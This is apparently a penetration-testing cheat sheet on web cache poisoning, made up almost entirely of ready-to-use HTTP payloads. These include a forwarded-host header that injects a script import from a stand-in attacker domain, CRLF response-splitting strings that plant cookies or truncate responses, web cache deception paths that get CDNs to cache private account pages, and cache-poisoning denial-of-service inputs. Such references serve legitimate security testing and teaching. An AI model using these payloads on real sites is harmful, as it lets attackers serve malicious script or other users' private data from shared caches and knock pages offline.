---
title: "Web Cache Poisoning Cheat Sheet: Headers and Cache Keys"
description: >-
  Web cache poisoning probes for unkeyed headers, cache-key discovery, response splitting, parameter cloaking and clean-request verification.
icon: flask
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Web Cache Poisoning

## Web Cache Poisoning — Cheat Sheet

{% hint style="info" %}
**What is Web Cache Poisoning?**

Web cache poisoning stores a response influenced by input that the cache does not include in its key. Other requests can then receive that altered response. Proving the issue requires a clean follow-up request to receive the marker from cache.
{% endhint %}

<details open>

<summary>Unkeyed Header Inputs</summary>

{% code title="Reverse proxies / CDNs that trust X-Forwarded-Host" overflow="wrap" %}
```http
X-Forwarded-Host: evil-attacker.com
```
{% endcode %}

{% code title="XFH reflected unsanitized into HTML body" overflow="wrap" %}
```http
X-Forwarded-Host: evil.com"><script>import('//evil.com/x.js')</script>
```
{% endcode %}

{% code title="Akamai / custom origin configs" overflow="wrap" %}
```http
X-Host: evil-attacker.com
```
{% endcode %}

{% code title="Send together with X-Forwarded-Host: evil.com" overflow="wrap" %}
```http
X-Forwarded-Scheme: http
```
{% endcode %}

{% code title="Nginx / many app frameworks" overflow="wrap" %}
```http
X-Forwarded-Proto: http
```
{% endcode %}

{% code title="Apache mod_proxy chains" overflow="wrap" %}
```http
X-Forwarded-Server: evil-attacker.com
```
{% endcode %}

{% code title="IIS, Symfony front controllers" overflow="wrap" %}
```http
X-Original-URL: /admin
```
{% endcode %}

</details>

<details open>

<summary>Cache-Key Probing &amp; Discovery</summary>

{% code title="Mandatory safety step" overflow="wrap" %}
```http
GET /?cb=zxcv1 HTTP/1.1
X-Forwarded-Host: canary123.attacker.com
```
{% endcode %}

{% code title="Origin-fetch verification" overflow="wrap" %}
```text
Pragma: no-cache
```
{% endcode %}

{% code title="Identifying unkeyed inputs" overflow="wrap" %}
```http
GET / HTTP/1.1
Host: target.com
Foo: bar123
```
{% endcode %}

{% code title="Unkeyed query params" overflow="wrap" %}
```http
GET /?utm_source=test HTTP/1.1
```
{% endcode %}

{% code title="Read response header to map the key" overflow="wrap" %}
```text
Vary: User-Agent
```
{% endcode %}

{% code title="Cache vs origin parser discrepancy" overflow="wrap" %}
```text
Accept-Encoding: gzip, deflate, br, identity, zs7d9
```
{% endcode %}

</details>

<details open>

<summary>Web Cache Deception</summary>

{% code title="CDN caches by extension; origin ignores suffix" overflow="wrap" %}
```http
GET /account/profile/nonexistent.css HTTP/1.1
```
{% endcode %}

{% code title="API returns same body for any path suffix" overflow="wrap" %}
```http
GET /api/me/wcd.js HTTP/1.1
```
{% endcode %}

{% code title="Cache/origin path-normalization mismatch" overflow="wrap" %}
```http
GET /settings/foo%2e%2e%2fbar.css HTTP/1.1
```
{% endcode %}

{% code title="Delimiter-parsing discrepancy" overflow="wrap" %}
```http
GET /account%00.css HTTP/1.1
```
{% endcode %}

{% code title="Extension-based cache rules" overflow="wrap" %}
```http
GET /account.css?x=1 HTTP/1.1
```
{% endcode %}

</details>

<details open>

<summary>Response-Splitting &amp; Header DoS</summary>

{% code title="Header value reflected into response headers" overflow="wrap" %}
```http
X-Forwarded-Host: evil.com%0d%0aSet-Cookie:%20poison=1
```
{% endcode %}

{% code title="Param reflected into Location/header" overflow="wrap" %}
```http
GET /?lang=en%0d%0aContent-Length:%200%0d%0a%0d%0a HTTP/1.1
```
{% endcode %}

{% code title="Cache limit &gt; origin limit (HHO variant)" overflow="wrap" %}
```http
X-Metadata-Header: AAAAAAAA...[~8KB of A's]...AAAA
```
{% endcode %}

{% code title="HMC / duplicate-header CPDoS" overflow="wrap" %}
```http
X-Forwarded-Host: a.com
X-Forwarded-Host: b.com
```
{% endcode %}

{% code title="Cached 400/403/404 denial" overflow="wrap" %}
```http
X-Forwarded-Host: target.com\n\rEvil
```
{% endcode %}

</details>

<details open>

<summary>Parameter Cloaking &amp; Internal Cache</summary>

{% code title="Ruby on Rails / parsers that split on ;" overflow="wrap" %}
```http
GET /?keyed=1;excluded_param=cachebuster HTTP/1.1
```
{% endcode %}

{% code title="JSONP / callback reflection" overflow="wrap" %}
```http
GET /?callback=poison;utm_content=x HTTP/1.1
```
{% endcode %}

{% code title="First-vs-last param precedence mismatch" overflow="wrap" %}
```http
GET /?utm_source=x&utm_source=evil HTTP/1.1
```
{% endcode %}

{% code title="Poisoned static asset imported site-wide" overflow="wrap" %}
```http
GET /js/app.js?cb=1 HTTP/1.1
X-Forwarded-Host: evil.com
```
{% endcode %}

</details>
